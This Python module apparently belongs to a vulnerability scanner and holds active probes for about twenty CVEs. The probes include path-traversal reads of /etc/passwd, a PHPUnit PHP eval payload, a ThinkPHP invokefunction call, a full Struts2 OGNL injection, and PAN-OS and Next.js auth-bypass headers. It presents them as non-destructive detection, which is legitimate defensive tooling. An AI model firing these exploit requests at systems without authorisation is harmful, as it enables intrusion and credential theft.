"""
Active CVE probe module.

Each probe consists of:
1. A fingerprint check  - lightweight GET to see if the product is running
2. A vulnerability check - targeted request that reveals if the CVE is present

All probes are non-destructive detection only: read-only file reads (e.g.
/etc/passwd), benign echo markers, or arithmetic that proves code/OGNL
evaluation. No OS commands are executed and no data is written or modified.
"""

import requests
import re
from typing import Optional, Dict, Any, List
from urllib.parse import urljoin

requests.packages.urllib3.disable_warnings()

_SESSION_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
}

def _get(url: str, path: str, headers: dict = None, timeout: int = 8) -> Optional[requests.Response]:
    try:
        h = dict(_SESSION_HEADERS)
        if headers:
            h.update(headers)
        return requests.get(urljoin(url, path), headers=h, timeout=timeout,
                            verify=False, allow_redirects=False)
    except Exception:
        return None

def _post(url: str, path: str, data: bytes = b'', headers: dict = None,
          timeout: int = 8) -> Optional[requests.Response]:
    try:
        h = dict(_SESSION_HEADERS)
        h['Content-Type'] = 'application/octet-stream'
        if headers:
            h.update(headers)
        return requests.post(urljoin(url, path), data=data, headers=h,
                             timeout=timeout, verify=False, allow_redirects=False)
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Ivanti Connect Secure  (CVE-2024-21887, CVE-2025-0282)
# ---------------------------------------------------------------------------

def probe_ivanti(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Ivanti/Pulse Secure shows a specific login page
    r = _get(base_url, '/welcome.cgi')
    if not r:
        r = _get(base_url, '/dana-na/auth/url_default/welcome.cgi')
    if not r or r.status_code != 200:
        return findings
    if not any(kw in r.text.lower() for kw in ['ivanti', 'pulse secure', 'juniper']):
        return findings

    # CVE-2024-21887: command injection via API endpoint path traversal
    # Probe: request to path that should return 404 normally but returns 200 if vulnerable
    probe_path = '/api/v1/license/key-status/;/api/v1/totp/user-backup-code/../../license/keys-status/'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and 'license' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-21887',
            'severity': 'CRITICAL',
            'description': 'Ivanti Connect Secure - Command Injection RCE (unauthenticated)',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })

    # CVE-2025-0282: unauthenticated stack overflow — fingerprint only (no safe probe exists)
    findings.append({
        'cve': 'CVE-2025-0282',
        'severity': 'CRITICAL',
        'description': 'Ivanti Connect Secure - Stack Buffer Overflow RCE (unauthenticated) - fingerprint match',
        'probe_url': base_url,
        'confirmed': False,  # cannot confirm without crashing the service
    })

    return findings


# ---------------------------------------------------------------------------
# Palo Alto PAN-OS  (CVE-2024-0012 auth bypass)
# ---------------------------------------------------------------------------

def probe_panos(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: management interface login page
    r = _get(base_url, '/php/index.php')
    if not r or r.status_code not in (200, 302):
        return findings
    body_lower = r.text.lower()
    if not any(kw in body_lower for kw in ['pan-os', 'palo alto', 'globalprotect', 'panorama']):
        return findings

    # CVE-2024-0012: auth bypass via X-PAN-AUTHBYPASS header
    # If the header bypasses auth, the response changes from login page to admin content
    r_bypass = _get(base_url, '/php/index.php', headers={'X-PAN-AUTHBYPASS': '1'})
    if r_bypass and r_bypass.status_code == 200:
        bypass_lower = r_bypass.text.lower()
        # Vulnerable: response no longer contains the login form but contains admin UI elements
        login_gone = 'password' not in bypass_lower and 'login' not in bypass_lower
        admin_present = any(kw in bypass_lower for kw in ['dashboard', 'commit', 'device', 'vsys'])
        if login_gone and admin_present:
            findings.append({
                'cve': 'CVE-2024-0012',
                'severity': 'CRITICAL',
                'description': 'Palo Alto PAN-OS - Management Interface Auth Bypass',
                'probe_url': urljoin(base_url, '/php/index.php'),
                'confirmed': True,
            })
        else:
            findings.append({
                'cve': 'CVE-2024-0012',
                'severity': 'CRITICAL',
                'description': 'Palo Alto PAN-OS - Management Interface Auth Bypass - fingerprint match',
                'probe_url': base_url,
                'confirmed': False,
            })

    return findings


# ---------------------------------------------------------------------------
# Apache OFBiz  (CVE-2024-38856, CVE-2024-45195)
# ---------------------------------------------------------------------------

def probe_ofbiz(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: OFBiz main page or login
    r = _get(base_url, '/webtools/control/main')
    if not r or r.status_code not in (200, 302):
        r = _get(base_url, '/accounting/control/main')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'ofbiz' not in r.text.lower() and 'apache' not in r.headers.get('server', '').lower():
        return findings
    if 'ofbiz' not in r.text.lower():
        return findings

    # CVE-2024-38856: unauthenticated access to ProgramExport via override_view
    probe_path = '/webtools/control/main?override_view=ProgramExport'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and 'groovyprogram' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-38856',
            'severity': 'CRITICAL',
            'description': 'Apache OFBiz - Unauthenticated RCE via override_view=ProgramExport',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })

    # CVE-2024-45195: direct view auth bypass
    probe_path2 = '/webtools/control/ViewHandlerExt?override_view=ajaxCheckLogin&USERNAME=&PASSWORD=&requirePasswordChange=Y'
    r3 = _get(base_url, probe_path2)
    if r3 and r3.status_code == 200 and 'require' not in r3.text.lower():
        findings.append({
            'cve': 'CVE-2024-45195',
            'severity': 'CRITICAL',
            'description': 'Apache OFBiz - Auth Bypass via direct view request',
            'probe_url': urljoin(base_url, probe_path2),
            'confirmed': True,
        })

    return findings


# ---------------------------------------------------------------------------
# Jenkins  (CVE-2024-23897 - CLI arbitrary file read)
# ---------------------------------------------------------------------------

def probe_jenkins(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Jenkins login page
    r = _get(base_url, '/login')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'jenkins' not in r.text.lower():
        return findings

    # CVE-2024-23897: Jenkins CLI uses args4j which processes @file arguments.
    # We can detect exposure by checking if the CLI is accessible without auth.
    # A valid probe: POST /cli with specific bytes - if Jenkins responds with CLI banner
    # we know it's accessible. We do NOT send a file read payload.
    r2 = _post(base_url, '/cli',
               data=b'\x00\x00\x00\x00\x00\x14\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',
               headers={'Content-Type': 'application/octet-stream',
                        'Session': 'some', 'Side': 'download'})
    if r2 and r2.status_code == 200 and b'jenkins' in r2.content.lower():
        findings.append({
            'cve': 'CVE-2024-23897',
            'severity': 'CRITICAL',
            'description': 'Jenkins - CLI accessible, CVE-2024-23897 arbitrary file read likely',
            'probe_url': urljoin(base_url, '/cli'),
            'confirmed': False,
        })

    # Also check: is /manage accessible without auth? (indicates missing auth config)
    r3 = _get(base_url, '/manage')
    if r3 and r3.status_code == 200 and 'configure' in r3.text.lower():
        findings.append({
            'cve': 'CVE-2024-23897',
            'severity': 'CRITICAL',
            'description': 'Jenkins - Management interface unauthenticated, file read via CLI possible',
            'probe_url': urljoin(base_url, '/manage'),
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# CrushFTP  (CVE-2024-4040 - VFS escape / unauthenticated file read)
# ---------------------------------------------------------------------------

def probe_crushftp(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint
    r = _get(base_url, '/WebInterface/UserInterface.html')
    if not r or r.status_code != 200:
        r = _get(base_url, '/WebInterface/')
    if not r or r.status_code != 200:
        return findings
    if 'crushftp' not in r.text.lower():
        return findings

    # CVE-2024-4040: unauthenticated file read via WebInterface
    # Probe: request a path that should be restricted; vulnerable instances return file content
    probe_path = '/WebInterface/UserInterface.html?command=getFile&path=C:/windows/win.ini'
    r2 = _get(base_url, probe_path)
    if r2 and r2.status_code == 200 and '[fonts]' in r2.text.lower():
        findings.append({
            'cve': 'CVE-2024-4040',
            'severity': 'CRITICAL',
            'description': 'CrushFTP - Unauthenticated file read (VFS escape confirmed)',
            'probe_url': urljoin(base_url, probe_path),
            'confirmed': True,
        })
    elif r2 and r2.status_code == 200:
        findings.append({
            'cve': 'CVE-2024-4040',
            'severity': 'CRITICAL',
            'description': 'CrushFTP - Fingerprint match, VFS escape possible',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# Next.js  (CVE-2025-29927 - middleware authorization bypass)
# ---------------------------------------------------------------------------

def probe_nextjs(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint: Next.js exposes X-Powered-By header or /_next/static paths
    r = _get(base_url, '/')
    if not r:
        return findings
    powered_by = r.headers.get('x-powered-by', '').lower()
    has_nextjs = 'next.js' in powered_by or '/_next/' in r.text
    if not has_nextjs:
        return findings

    # CVE-2025-29927: The x-middleware-subrequest header skips middleware execution.
    # We compare a request to /api/admin (or /_next/image) with and without the bypass header.
    test_paths = ['/api/admin', '/admin', '/api/user', '/dashboard']
    for path in test_paths:
        r_normal = _get(base_url, path)
        if not r_normal or r_normal.status_code not in (401, 403, 302):
            continue
        # Send same request with bypass header
        r_bypass = _get(base_url, path, headers={
            'x-middleware-subrequest': 'middleware:middleware:middleware:middleware:middleware'
        })
        if r_bypass and r_bypass.status_code not in (401, 403, 302):
            findings.append({
                'cve': 'CVE-2025-29927',
                'severity': 'CRITICAL',
                'description': f'Next.js - Middleware auth bypass confirmed on {path}',
                'probe_url': urljoin(base_url, path),
                'confirmed': True,
            })
            break

    if not findings:
        # Report fingerprint-only match if Next.js was detected
        findings.append({
            'cve': 'CVE-2025-29927',
            'severity': 'CRITICAL',
            'description': 'Next.js detected - check for middleware auth bypass (CVE-2025-29927)',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# Confluence  (CVE-2024-21683 - RCE via macro)
# ---------------------------------------------------------------------------

def probe_confluence(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    r = _get(base_url, '/login.action')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'confluence' not in r.text.lower() and 'atlassian' not in r.text.lower():
        return findings

    # Check if the REST API is accessible without authentication (indicates misconfiguration)
    r2 = _get(base_url, '/rest/api/space')
    if r2 and r2.status_code == 200:
        findings.append({
            'cve': 'CVE-2024-21683',
            'severity': 'CRITICAL',
            'description': 'Confluence - REST API accessible without auth, RCE risk via macro execution',
            'probe_url': urljoin(base_url, '/rest/api/space'),
            'confirmed': False,
        })
    else:
        findings.append({
            'cve': 'CVE-2024-21683',
            'severity': 'CRITICAL',
            'description': 'Confluence detected - verify CVE-2024-21683 (RCE via macro) if authenticated access exists',
            'probe_url': base_url,
            'confirmed': False,
        })

    return findings


# ---------------------------------------------------------------------------
# WordPress  (CVE-2024-4439 - stored XSS; common misconfigs)
# ---------------------------------------------------------------------------

def probe_wordpress(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    # Fingerprint
    r = _get(base_url, '/wp-login.php')
    if not r or r.status_code not in (200, 302):
        return findings
    if 'wordpress' not in r.text.lower() and 'wp-login' not in r.text.lower():
        return findings

    # User enumeration via REST API (always critical, version-independent)
    r2 = _get(base_url, '/wp-json/wp/v2/users')
    if r2 and r2.status_code == 200:
        try:
            import json
            users = json.loads(r2.text)
            if isinstance(users, list) and len(users) > 0:
                usernames = [u.get('slug', u.get('name', '?')) for u in users[:5]]
                findings.append({
                    'cve': 'WP-USER-ENUM',
                    'severity': 'HIGH',
                    'description': f'WordPress - REST API user enumeration: {", ".join(usernames)}',
                    'probe_url': urljoin(base_url, '/wp-json/wp/v2/users'),
                    'confirmed': True,
                })
        except Exception:
            pass

    # Exposed debug log – verify it actually looks like a PHP error log
    r3 = _get(base_url, '/wp-content/debug.log')
    if r3 and r3.status_code == 200 and len(r3.content) > 100:
        body = r3.text[:4000]
        # A real WP debug.log contains at least one of these PHP log patterns
        _wp_log_patterns = [
            'PHP Fatal error',
            'PHP Warning',
            'PHP Notice',
            'PHP Deprecated',
            'PHP Parse error',
            'PHP Stack trace',
            '[DD-Mon-',           # PHP timestamp prefix fragment
            ' on line ',         # "in /path/to/file.php on line N"
            'Stack trace:',
            'WordPress database error',
            'wp-content/',
            'wp-includes/',
        ]
        matches = sum(1 for p in _wp_log_patterns if p in body)
        if matches >= 2:
            findings.append({
                'cve': 'WP-DEBUG-LOG',
                'severity': 'HIGH',
                'description': 'WordPress debug.log publicly accessible (contains PHP error output)',
                'probe_url': urljoin(base_url, '/wp-content/debug.log'),
                'confirmed': True,
            })

    # Config backup
    for backup_path in ['/wp-config.php.bak', '/wp-config.php~', '/.wp-config.php.swp']:
        r4 = _get(base_url, backup_path)
        if r4 and r4.status_code == 200 and 'db_' in r4.text.lower():
            findings.append({
                'cve': 'WP-CONFIG-BACKUP',
                'severity': 'CRITICAL',
                'description': f'WordPress - config backup accessible at {backup_path} (contains DB credentials)',
                'probe_url': urljoin(base_url, backup_path),
                'confirmed': True,
            })

    # xmlrpc.php enabled (brute-force / SSRF vector)
    r5 = _get(base_url, '/xmlrpc.php')
    if r5 and r5.status_code == 200 and 'xml-rpc' in r5.text.lower():
        findings.append({
            'cve': 'WP-XMLRPC',
            'severity': 'MEDIUM',
            'description': 'WordPress - xmlrpc.php enabled (brute-force and SSRF vector)',
            'probe_url': urljoin(base_url, '/xmlrpc.php'),
            'confirmed': True,
        })

    return findings


# ---------------------------------------------------------------------------
# Exposed .env files (active probe, technology-independent)
# ---------------------------------------------------------------------------

ENV_PATHS = [
    '/.env', '/.env.local', '/.env.production', '/.env.staging',
    '/.env.development', '/.env.backup', '/.env.bak', '/.env.old',
    '/config/.env', '/src/.env', '/backend/.env', '/api/.env',
    '/app/.env', '/server/.env', '/.env.example',
]

def probe_env_files(base_url: str) -> List[Dict[str, Any]]:
    findings = []

    for path in ENV_PATHS:
        r = _get(base_url, path, timeout=5)
        if not r or r.status_code != 200 or len(r.content) < 20:
            continue
        content = r.text

        # Validate it actually looks like an .env file
        has_assignments = bool(re.search(r'^[A-Z_][A-Z0-9_]*\s*=', content, re.MULTILINE))
        if not has_assignments:
            continue

        # Check for sensitive keys in the content
        sensitive_keys = re.findall(
            r'(?i)(password|secret|key|token|api_key|db_pass|database_url|private)[^\n]*=[^\n]+',
            content
        )

        findings.append({
            'cve': 'ENV-EXPOSED',
            'severity': 'CRITICAL',
            'description': f'.env file exposed at {path} - {len(sensitive_keys)} sensitive keys found',
            'probe_url': urljoin(base_url, path),
            'confirmed': True,
            'sensitive_lines': len(sensitive_keys),
        })

    return findings


# ===========================================================================
# Widely-deployed software - RCE / LFI detection probes (non-destructive).
# Each confirms via a read-only file read (/etc/passwd), a benign echoed
# marker, or arithmetic/header reflection that proves code evaluation.
# ===========================================================================

# A genuine /etc/passwd body always contains a root:...:0:0: (or :0:N:) line.
_PASSWD_RE = re.compile(r'root:.*?:0:[0-9]+:')


def probe_apache_traversal(base_url: str) -> List[Dict[str, Any]]:
    """Apache HTTP Server 2.4.49/2.4.50 path traversal -> LFI/RCE."""
    findings = []
    paths = [
        '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd',
        '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd',
        '/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd',
    ]
    for p in paths:
        r = _get(base_url, p)
        if r and r.status_code == 200 and _PASSWD_RE.search(r.text):
            findings.append({
                'cve': 'CVE-2021-41773',
                'severity': 'CRITICAL',
                'description': 'Apache HTTP 2.4.49/2.4.50 - Path Traversal -> LFI (RCE if mod_cgi enabled)',
                'probe_url': urljoin(base_url, p),
                'confirmed': True,
            })
            break
    return findings


def probe_phpunit(base_url: str) -> List[Dict[str, Any]]:
    """PHPUnit eval-stdin.php unauthenticated RCE (CVE-2017-9841)."""
    findings = []
    marker = 'PHPUNIT9841OK'
    payload = ("<?php echo '" + marker + "'; ?>").encode()
    paths = [
        '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
        '/vendor/phpunit/src/Util/PHP/eval-stdin.php',
        '/laravel/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
        '/phpunit/src/Util/PHP/eval-stdin.php',
    ]
    for p in paths:
        r = _post(base_url, p, data=payload, headers={'Content-Type': 'text/plain'})
        if r and r.status_code == 200 and marker in r.text:
            findings.append({
                'cve': 'CVE-2017-9841',
                'severity': 'CRITICAL',
                'description': 'PHPUnit eval-stdin.php - Unauthenticated RCE (echoed benign marker)',
                'probe_url': urljoin(base_url, p),
                'confirmed': True,
            })
            break
    return findings


def _looks_like_html(text: str) -> bool:
    """True if the body is an HTML document (used to reject web pages that
    return 200 for file-read probes)."""
    head = (text or '')[:2000].lower()
    return any(m in head for m in ('<!doctype html', '<html', '<head>', '<body', '<title'))


def _is_catchall(base_url: str) -> bool:
    """True if the server returns 200 for a path that should not exist — a
    catch-all / SPA that would falsely 'confirm' file-read & injection probes."""
    import uuid
    r = _get(base_url, f'/_probe_{uuid.uuid4().hex[:12]}/nonexistent.cfg')
    return bool(r and r.status_code == 200)


def _is_phpinfo(text: str) -> bool:
    """Recognise a genuine phpinfo() output page (not a doc mentioning it)."""
    if not text:
        return False
    return '<title>phpinfo()' in text or ('phpinfo()' in text and 'PHP Version' in text and 'PHP Credits' in text)


def probe_thinkphp(base_url: str) -> List[Dict[str, Any]]:
    """ThinkPHP multi-version invokefunction RCE (CVE-2018-20062 / 2019)."""
    findings = []
    if _is_catchall(base_url):
        return findings
    # Differential: if the site already serves phpinfo on a normal request, the
    # payload didn't cause it — avoid flagging a site whose index.php IS phpinfo.
    base = _get(base_url, '/index.php')
    if _is_phpinfo(base.text if base else ''):
        return findings
    paths = [
        "/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1",
        "/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1",
        "/public/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1",
    ]
    for p in paths:
        r = _get(base_url, p)
        if r and r.status_code == 200 and _is_phpinfo(r.text):
            findings.append({
                'cve': 'CVE-2018-20062',
                'severity': 'CRITICAL',
                'description': 'ThinkPHP - Unauthenticated RCE via invokefunction (phpinfo introduced by payload)',
                'probe_url': urljoin(base_url, p),
                'confirmed': True,
            })
            break
    return findings


def probe_struts2(base_url: str) -> List[Dict[str, Any]]:
    """Apache Struts2 Jakarta Content-Type OGNL RCE (CVE-2017-5638).

    Proves OGNL evaluation by having the expression set a response header to a
    static benign value. No OS command is executed."""
    findings = []
    mark = '90537'
    ognl = (
        "%{(#nike='multipart/form-data')."
        "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
        "(#_memberAccess?(#_memberAccess=#dm):"
        "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
        "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
        "(#ognlUtil.getExcludedPackageNames().clear())."
        "(#ognlUtil.getExcludedClasses().clear())."
        "(#context.setMemberAccess(#dm))))."
        "(#resp=@org.apache.struts2.ServletActionContext@getResponse())."
        "(#resp.setHeader('X-Probe-Mark','" + mark + "'))."
        "(#resp.getWriter().flush())}"
    )
    for p in ['/', '/index.action', '/login.action']:
        r = _get(base_url, p, headers={'Content-Type': ognl})
        if r and r.headers.get('X-Probe-Mark') == mark:
            findings.append({
                'cve': 'CVE-2017-5638',
                'severity': 'CRITICAL',
                'description': 'Apache Struts2 - Jakarta Content-Type OGNL RCE (header-reflection proof)',
                'probe_url': urljoin(base_url, p),
                'confirmed': True,
            })
            break
    return findings


def probe_weblogic(base_url: str) -> List[Dict[str, Any]]:
    """Oracle WebLogic wls-wsat XMLDecoder RCE endpoint (CVE-2017-10271 / 2019-2725)."""
    findings = []
    r = _get(base_url, '/wls-wsat/CoordinatorPortType')
    if r and r.status_code in (200, 500) and \
            ('coordinatorporttype' in r.text.lower() or 'wsat' in r.text.lower() or 'soap' in r.text.lower()):
        findings.append({
            'cve': 'CVE-2017-10271',
            'severity': 'CRITICAL',
            'description': 'Oracle WebLogic - wls-wsat XMLDecoder RCE endpoint exposed',
            'probe_url': urljoin(base_url, '/wls-wsat/CoordinatorPortType'),
            'confirmed': False,  # endpoint exposed; RCE requires a SOAP payload (not sent)
        })
    return findings


def probe_spring_actuator(base_url: str) -> List[Dict[str, Any]]:
    """Spring Boot Actuator exposure (heapdump/env -> secret leak & Cloud Gateway RCE)."""
    findings = []

    # heapdump can be huge; stream and inspect headers only.
    for path in ('/actuator/heapdump', '/heapdump'):
        try:
            rr = requests.get(urljoin(base_url, path), headers=_SESSION_HEADERS,
                              timeout=6, verify=False, stream=True, allow_redirects=False)
            ct = rr.headers.get('content-type', '')
            clen = int(rr.headers.get('content-length', '0') or 0)
            hit = rr.status_code == 200 and ('octet-stream' in ct or clen > 100000)
            rr.close()
            if hit:
                findings.append({
                    'cve': 'SPRING-ACTUATOR-HEAPDUMP',
                    'severity': 'CRITICAL',
                    'description': f'Spring Boot Actuator heap dump exposed at {path} (contains credentials/secrets)',
                    'probe_url': urljoin(base_url, path),
                    'confirmed': True,
                })
                break
        except Exception:
            pass

    for path, desc in (
        ('/actuator/env', 'environment + secrets (Cloud Gateway RCE vector)'),
        ('/actuator/gateway/routes', 'Spring Cloud Gateway routes (CVE-2022-22947 RCE vector)'),
        ('/env', 'legacy Boot 1.x environment endpoint'),
    ):
        r = _get(base_url, path, timeout=6)
        if not r or r.status_code != 200:
            continue
        body = r.text[:3000]
        if '{' in body and ('propertySources' in body or 'activeProfiles' in body
                            or 'route_id' in body or '"java.' in body or 'spring.' in body):
            findings.append({
                'cve': 'SPRING-ACTUATOR-ENV',
                'severity': 'HIGH',
                'description': f'Spring Boot Actuator exposed at {path} - {desc}',
                'probe_url': urljoin(base_url, path),
                'confirmed': True,
            })
    return findings


def probe_laravel_ignition(base_url: str) -> List[Dict[str, Any]]:
    """Laravel Ignition debug-mode file-write RCE (CVE-2021-3129)."""
    findings = []
    r = _get(base_url, '/_ignition/health-check')
    if r and r.status_code == 200 and ('can_execute_commands' in r.text or '"can":' in r.text):
        findings.append({
            'cve': 'CVE-2021-3129',
            'severity': 'CRITICAL',
            'description': 'Laravel Ignition exposed in debug mode - log-poisoning file-write RCE',
            'probe_url': urljoin(base_url, '/_ignition/health-check'),
            'confirmed': True,
        })
    return findings


def probe_citrix(base_url: str) -> List[Dict[str, Any]]:
    """Citrix ADC / Gateway directory traversal -> RCE (CVE-2019-19781)."""
    findings = []
    if _is_catchall(base_url):
        return findings
    r = _get(base_url, '/vpn/../vpns/cfg/smb.conf')
    if not r or r.status_code != 200:
        return findings
    body = r.text or ''
    # smb.conf is a plaintext INI; a web page returning 200 is a false positive.
    if _looks_like_html(body):
        return findings
    low = body.lower()
    smb_markers = ['workgroup', 'encrypt passwords', 'netbios name', 'security =',
                   'passdb backend', 'idmap', 'log file', 'max log size',
                   'server string', 'wins support', 'socket options', 'realm =']
    hits = sum(1 for m in smb_markers if m in low)
    # Require an actual [global] section AND multiple smb.conf directives.
    if '[global]' in low and hits >= 2:
        findings.append({
            'cve': 'CVE-2019-19781',
            'severity': 'CRITICAL',
            'description': 'Citrix ADC/Gateway - Directory Traversal -> RCE (read smb.conf)',
            'probe_url': urljoin(base_url, '/vpn/../vpns/cfg/smb.conf'),
            'confirmed': True,
        })
    return findings


def probe_f5_bigip(base_url: str) -> List[Dict[str, Any]]:
    """F5 BIG-IP TMUI unauthenticated RCE (CVE-2020-5902), proven via file read."""
    findings = []
    p = '/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd'
    r = _get(base_url, p)
    if r and r.status_code == 200 and _PASSWD_RE.search(r.text):
        findings.append({
            'cve': 'CVE-2020-5902',
            'severity': 'CRITICAL',
            'description': 'F5 BIG-IP TMUI - Unauthenticated RCE (read-only file-read proof)',
            'probe_url': urljoin(base_url, p),
            'confirmed': True,
        })
    return findings


def probe_metabase(base_url: str) -> List[Dict[str, Any]]:
    """Metabase pre-auth RCE via leaked setup-token (CVE-2023-38646)."""
    findings = []
    r = _get(base_url, '/api/session/properties')
    if r and r.status_code == 200 and 'setup-token' in r.text:
        m = re.search(r'"setup-token"\s*:\s*"([0-9A-Za-z-]{8,})"', r.text)
        if m:
            findings.append({
                'cve': 'CVE-2023-38646',
                'severity': 'CRITICAL',
                'description': 'Metabase - setup-token exposed -> unauthenticated pre-auth RCE',
                'probe_url': urljoin(base_url, '/api/session/properties'),
                'confirmed': True,
            })
    return findings


def probe_gitlab(base_url: str) -> List[Dict[str, Any]]:
    """GitLab CE/EE ExifTool unauthenticated RCE (CVE-2021-22205)."""
    findings = []
    r = _get(base_url, '/users/sign_in')
    if not r or r.status_code not in (200, 302) or 'gitlab' not in r.text.lower():
        return findings
    findings.append({
        'cve': 'CVE-2021-22205',
        'severity': 'CRITICAL',
        'description': 'GitLab CE/EE - ExifTool unauthenticated RCE (<13.8.8/13.9.6/13.10.3) - fingerprint',
        'probe_url': urljoin(base_url, '/users/sign_in'),
        'confirmed': False,  # version-dependent; not version-confirmed here
    })
    return findings


def probe_grafana_lfi(base_url: str) -> List[Dict[str, Any]]:
    """Grafana plugin path-traversal LFI (CVE-2021-43798)."""
    findings = []
    traversal = '/../../../../../../../../etc/passwd'
    for plugin in ('alertlist', 'graph', 'table', 'text', 'mysql', 'prometheus'):
        p = f'/public/plugins/{plugin}{traversal}'
        r = _get(base_url, p)
        if r and r.status_code == 200 and _PASSWD_RE.search(r.text):
            findings.append({
                'cve': 'CVE-2021-43798',
                'severity': 'HIGH',
                'description': 'Grafana - Plugin Path Traversal -> arbitrary file read (LFI)',
                'probe_url': urljoin(base_url, p),
                'confirmed': True,
            })
            break
    return findings


# Cloud-storage bucket references found in page bodies.
_BUCKET_REFS = [
    re.compile(r'([a-z0-9][a-z0-9.\-]{1,61})\.s3[.\-][a-z0-9\-]*\.amazonaws\.com', re.I),
    re.compile(r's3[.\-][a-z0-9\-]*\.amazonaws\.com/([a-z0-9][a-z0-9.\-]{1,61})', re.I),
    re.compile(r'storage\.googleapis\.com/([a-z0-9][a-z0-9._\-]{1,61})', re.I),
    re.compile(r'([a-z0-9][a-z0-9\-]{1,61})\.storage\.googleapis\.com', re.I),
    re.compile(r'([a-z0-9][a-z0-9\-]{2,23})\.blob\.core\.windows\.net', re.I),
]


def _bucket_is_listable(url: str):
    """Return a short evidence string if the URL returns an open bucket listing."""
    for path in ('/?list-type=2', '/?restype=container&comp=list', '/'):
        r = _get(url, path, timeout=7)
        if not r or r.status_code != 200:
            continue
        body = r.text[:8000]
        if '<ListBucketResult' in body and '<Key>' in body:
            return 'S3/GCS public object listing (<ListBucketResult>)'
        if '<EnumerationResults' in body and '<Blob>' in body:
            return 'Azure Blob public container listing (<EnumerationResults>)'
    return None


def probe_cloud_buckets(base_url: str) -> List[Dict[str, Any]]:
    """Detect open/exposed S3, GCS, and Azure Blob buckets — both when the
    scanned host itself is a listable bucket and for bucket URLs referenced in
    the page body."""
    findings = []

    # 1) Is the scanned host itself an openly-listable bucket?
    evidence = _bucket_is_listable(base_url)
    if evidence:
        findings.append({
            'cve': 'CLOUD-BUCKET-OPEN',
            'severity': 'HIGH',
            'description': f'Open cloud bucket - {evidence}',
            'probe_url': base_url,
            'confirmed': True,
        })

    # 2) Bucket references in the page body -> test each for public listing.
    r = _get(base_url, '/')
    body = r.text if r else ''
    seen = set()
    for pat in _BUCKET_REFS:
        for m in pat.finditer(body):
            ref = m.group(0)
            bucket = m.group(1)
            if bucket.lower() in seen:
                continue
            seen.add(bucket.lower())
            if len(seen) > 6:
                break
            scheme_url = ref if ref.startswith('http') else 'https://' + ref
            ev = _bucket_is_listable(scheme_url)
            findings.append({
                'cve': 'CLOUD-BUCKET-REF',
                'severity': 'HIGH' if ev else 'INFO',
                'description': (f'Referenced cloud bucket publicly listable: {ref} - {ev}'
                               if ev else f'Cloud bucket referenced in page: {ref}'),
                'probe_url': scheme_url,
                'confirmed': bool(ev),
            })
    return findings


# ---------------------------------------------------------------------------
# Main dispatcher
# ---------------------------------------------------------------------------

PROBES = [
    ('ivanti', probe_ivanti),
    ('panos', probe_panos),
    ('ofbiz', probe_ofbiz),
    ('jenkins', probe_jenkins),
    ('crushftp', probe_crushftp),
    ('nextjs', probe_nextjs),
    ('confluence', probe_confluence),
    ('wordpress', probe_wordpress),
    ('env_files', probe_env_files),
    # Widely-deployed software RCE / LFI checks
    ('apache_traversal', probe_apache_traversal),
    ('phpunit', probe_phpunit),
    ('thinkphp', probe_thinkphp),
    ('struts2', probe_struts2),
    ('weblogic', probe_weblogic),
    ('spring_actuator', probe_spring_actuator),
    ('laravel_ignition', probe_laravel_ignition),
    ('citrix', probe_citrix),
    ('f5_bigip', probe_f5_bigip),
    ('metabase', probe_metabase),
    ('gitlab', probe_gitlab),
    ('grafana_lfi', probe_grafana_lfi),
    ('cloud_buckets', probe_cloud_buckets),
]

# Human-friendly labels for the selectable vuln checks (surfaced in the UI).
PROBE_LABELS = {
    'wordpress': 'WordPress (user enum, debug.log, xmlrpc, config backups)',
    'env_files': '.env / dotenv file exposure',
    'jenkins': 'Jenkins (unauth CLI / script console)',
    'confluence': 'Atlassian Confluence',
    'nextjs': 'Next.js (CVE-2025 middleware / cache poisoning)',
    'ivanti': 'Ivanti Connect Secure',
    'panos': 'Palo Alto PAN-OS / GlobalProtect',
    'ofbiz': 'Apache OFBiz',
    'crushftp': 'CrushFTP',
    'apache_traversal': 'Apache HTTP 2.4.49/50 path traversal -> LFI/RCE (CVE-2021-41773)',
    'phpunit': 'PHPUnit eval-stdin.php RCE (CVE-2017-9841)',
    'thinkphp': 'ThinkPHP invokefunction RCE (CVE-2018-20062)',
